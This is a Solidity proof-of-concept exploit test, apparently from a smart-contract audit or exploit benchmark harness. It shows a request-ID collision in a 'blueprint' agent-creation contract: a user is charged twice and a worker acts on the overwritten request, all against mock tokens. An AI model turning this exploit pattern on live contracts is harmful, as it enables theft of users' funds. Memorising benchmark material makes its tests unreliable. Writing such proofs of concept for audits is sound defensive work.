// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L08_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _setupPayment();
        _victim(USER);
        _attacker(WORKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("project");
        string memory proposal = "proposal";
        string memory url1 = "https://one";
        string memory url2 = "https://two";

        vm.prank(USER);
        bytes32 req1 = blueprint.createAgentWithToken(pid, proposal, address(0), url1, address(mockToken));

        vm.prank(USER);
        (bool ok2, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid, proposal, address(0), url2, address(mockToken)
            )
        );
        assertTrue(ok2, "second create should succeed to overwrite request");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "requestID collision");

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, req1);

        vm.prank(WORKER);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, req1, "updated-config");

        assertEq(mockToken.balanceOf(USER), 1000e18 - 200e18 - 10e18, "user paid twice plus update");
    }
}
